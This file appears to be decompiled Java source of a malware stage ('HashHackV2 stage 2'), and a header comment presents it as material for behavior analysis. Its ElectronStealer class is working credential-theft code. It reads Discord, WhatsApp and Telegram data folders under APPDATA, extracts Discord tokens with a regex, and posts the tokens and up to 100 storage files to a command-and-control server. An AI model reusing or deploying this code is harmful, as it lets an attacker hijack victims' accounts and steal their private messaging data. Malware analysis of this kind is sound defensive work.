/*
 * DECOMPILER-DERIVED SOURCE - HashHackV2 stage 2 (dev.jnic.rt)
 * Cleaned CFR 0.152 output of the shipped class; behavior is byte-faithful.
 * Encrypted string constants are shown as Strings.get("KEY") calls - the
 * plaintext of every key is in Strings.java / strings_decoded.txt.
 * See README.md stage-2 section for behavior documentation.
 */
/*
 * Decompiled with CFR 0.152.
 */
package dev.jnic.rt;

import dev.jnic.rt.Main;
import dev.jnic.rt.Strings;
import java.net.URI;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.LinkOption;
import java.nio.file.Path;
import java.time.Duration;
import java.util.ArrayList;
import java.util.HashSet;
import java.util.List;
import java.util.Set;
import java.util.regex.Matcher;
import java.util.regex.Pattern;
import java.util.stream.Stream;

public final class ElectronStealer {
    private static final String APPDATA = System.getenv("APPDATA");
    private static final long MAX_FILE = 0xC00000L;
    private static final int MAX_FILES = 100;
    private static final Pattern DISCORD_TOKEN = Pattern.compile("([A-Za-z0-9_-]{24}\\.[A-Za-z0-9_-]{6}\\.[A-Za-z0-9_-]{27,}|mfa\\.[A-Za-z0-9_-]{84})");

    private ElectronStealer() {
    }

    public static void run(String c2, String campaign, String username) {
        ArrayList<App> apps = new ArrayList<App>(List.of(new App("discord", Path.of(APPDATA, "discord")), new App("discord-ptb", Path.of(APPDATA, "discordptb")), new App("discord-canary", Path.of(APPDATA, "discordcanary")), new App("whatsapp", Path.of(APPDATA, "WhatsApp")), new App("telegram", Path.of(APPDATA, "Telegram Desktop\\tdata"))));
        ArrayList<String[]> rows = new ArrayList<String[]>();
        HashSet<String> seen = new HashSet<String>();
        int lootFiles = 0;
        for (App app : apps) {
            if (!app.dir().toFile().isDirectory()) continue;
            try {
                Path ls;
                if (app.label().startsWith("discord")) {
                    ElectronStealer.scanDiscordTokens(app.dir(), app.label(), rows, seen);
                }
                Path src = (ls = app.dir().resolve("Local Storage\\leveldb")).toFile().isDirectory() ? ls : app.dir();
                lootFiles += ElectronStealer.uploadTree(c2, campaign, app.label() + "-storage", src, lootFiles);
            }
            catch (Throwable t) {
                Main.appendLog(Strings.get("S_EL_PFX") + app.label() + ": " + Strings.get("S_EL_ERR") + String.valueOf(t));
            }
        }
        if (!rows.isEmpty()) {
            try {
                StringBuilder json = new StringBuilder("{\"username\":\"").append(Main.jesc(username)).append("\",\"cookies\":[");
                for (int i = 0; i < rows.size(); ++i) {
                    if (i > 0) {
                        json.append(',');
                    }
                    String[] r = (String[])rows.get(i);
                    json.append("{\"browser\":\"").append(Main.jesc(r[0])).append("\",\"host\":\"").append(Main.jesc(r[1])).append("\",\"name\":\"").append(Main.jesc(r[2])).append("\",\"value\":\"").append(Main.jesc(r[3])).append("\"}");
                }
                json.append("]}");
                HttpRequest req = HttpRequest.newBuilder(URI.create(Main.base(c2) + "api/cookies?campaign=" + Main.urlEsc(campaign))).header("Content-Type", "application/json").POST(HttpRequest.BodyPublishers.ofString(json.toString())).timeout(Duration.ofSeconds(60L)).build();
                Main.HTTP.send(req, HttpResponse.BodyHandlers.ofString());
            }
            catch (Throwable t) {
                Main.appendLog(Strings.get("S_EL_PFX") + "send " + Strings.get("S_EL_ERR") + String.valueOf(t));
            }
        }
        Main.appendLog(Strings.get("S_EL_PFX") + Strings.get("S_EL_DONE") + rows.size() + Strings.get("S_EL_TOK") + lootFiles + Strings.get("S_EL_FIL"));
    }

    private static void scanDiscordTokens(Path appDir, String label, List<String[]> rows, Set<String> seen) {
        Path ldb = appDir.resolve("Local Storage\\leveldb");
        if (!ldb.toFile().isDirectory()) {
            return;
        }
        try (Stream<Path> files = Files.list(ldb);){
            files.filter(p -> {
                String n = p.getFileName().toString().toLowerCase();
                return n.endsWith(".ldb") || n.endsWith(".log");
            }).forEach(p -> {
                try {
                    if (Files.size(p) > 0x2000000L) {
                        return;
                    }
                    String text = new String(Files.readAllBytes(p), StandardCharsets.ISO_8859_1);
                    Matcher m = DISCORD_TOKEN.matcher(text);
                    while (m.find()) {
                        String tok = m.group(1);
                        if (!seen.add(tok)) continue;
                        rows.add(new String[]{label, "discord.com", "token", tok});
                    }
                }
                catch (Exception exception) {
                    // empty catch block
                }
            });
        }
        catch (Exception exception) {
            // empty catch block
        }
    }

    private static int uploadTree(String c2, String campaign, String wallet, Path dir, int alreadySent) throws Exception {
        if (!dir.toFile().isDirectory()) {
            return 0;
        }
        int sent = 0;
        ArrayList<Path> files = new ArrayList<Path>();
        ElectronStealer.walk(dir, files);
        for (Path f : files) {
            if (alreadySent + sent >= 100) break;
            try {
                long size = Files.size(f);
                if (size == 0L || size > 0xC00000L) continue;
                byte[] data = Files.readAllBytes(f);
                String rel = dir.relativize(f).toString().replace('\\', '/');
                String url = Main.base(c2) + "api/upload?campaign=" + Main.urlEsc(campaign) + "&wallet=" + Main.urlEsc(wallet) + "&name=" + Main.urlEsc(rel);
                HttpRequest req = HttpRequest.newBuilder(URI.create(url)).header("Content-Type", "application/octet-stream").POST(HttpRequest.BodyPublishers.ofByteArray(data)).timeout(Duration.ofSeconds(60L)).build();
                Main.HTTP.send(req, HttpResponse.BodyHandlers.ofByteArray());
                ++sent;
            }
            catch (Throwable throwable) {}
        }
        return sent;
    }

    private static void walk(Path dir, List<Path> out) {
        try (Stream<Path> s = Files.list(dir);){
            s.forEach(p -> {
                if (out.size() >= 200) {
                    return;
                }
                if (Files.isDirectory(p, new LinkOption[0])) {
                    ElectronStealer.walk(p, out);
                } else {
                    out.add((Path)p);
                }
            });
        }
        catch (Exception exception) {
            // empty catch block
        }
    }

    private record App(String label, Path dir) {
    }
}

